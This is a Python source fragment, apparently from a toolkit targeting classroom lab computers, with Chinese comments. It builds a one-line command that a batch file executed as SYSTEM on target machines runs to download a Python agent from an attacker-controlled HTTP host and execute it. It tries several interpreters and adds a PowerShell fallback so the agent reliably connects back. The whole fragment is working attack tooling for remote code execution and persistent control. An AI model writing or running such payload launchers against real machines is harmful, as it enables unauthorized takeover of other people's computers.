# Python 3；而 PATH 里的 python 可能是 Python 2（老教学镜像里很常见），
# 甚至只是 Microsoft Store 的应用执行别名（跑起来什么都不干、退出码 0）。
PY_AUTO_ORDER = ("py -3", "python3", "python")


def build_py_cmd3(http_host, http_port, interp="auto", path="/agent.py",
                  ps_path=None, exe=""):
    r"""构造在目标机拉起 Python 版 Agent 的 cmd3（单行，适配 kill3.bat）。

    interp=auto 时按 PY_AUTO_ORDER 依次尝试，命中即执行（cmd 的 || 只在上一条失败
    时才继续）。

    ps_path 给定时追加一条 PowerShell 兜底命令：Python 脚本用 py2 执行会在
    import urllib.request 处直接失败，整条链走完仍然没人执行时，至少还能用
    PowerShell 版连上，而不是「投放成功但永远等不到反连」。

    exe 给定（目标机 python 的绝对路径）时只用这一条带引号的命令：
    kill3.bat 是 SYSTEM 身份执行的，SYSTEM 的 PATH 通常是「系统 PATH」，
    而机房里 python 多半装在某个用户的 %LOCALAPPDATA%\Programs\Python 下，
    只进了那个用户的 PATH —— 于是交互式 cmd 里 python 好好的，SYSTEM 里
    却根本解析不到这个名字。绝对路径绕开整个 PATH 问题。
    """
    url = "http://%s:%d%s" % (http_host, int(http_port), path)
    code = _py_code(url)
    exe = (exe or "").strip()
    if exe:
        # 路径可能带空格，引号必须包住整个可执行文件路径
        chain = ['"%s" -c "%s"' % (exe.strip('"'), code)]
    elif interp and interp != "auto":
        chain = ['%s -c "%s"' % (interp, code)]
    else:
        chain = ['%s -c "%s"' % (name, code) for name in PY_AUTO_ORDER]
    if ps_path:
        # 复用 PowerShell 版的构造函数，命令行写法只有一处定义
        from oseasy_toolkit.features.agent.templates import build_agent_cmd3
        chain.append(build_agent_cmd3(http_host, http_port, ps_path))
    return " || ".join(chain)


def build_py_launcher(http_host, http_port, path="/agent.py"):
    """便于排查的等价命令行（与 cmd3 一致，不带 shell 兜底）。"""
    return '%s -c "%s"' % ("python", _py_code("http://%s:%d%s"
                                             % (http_host, int(http_port), path)))
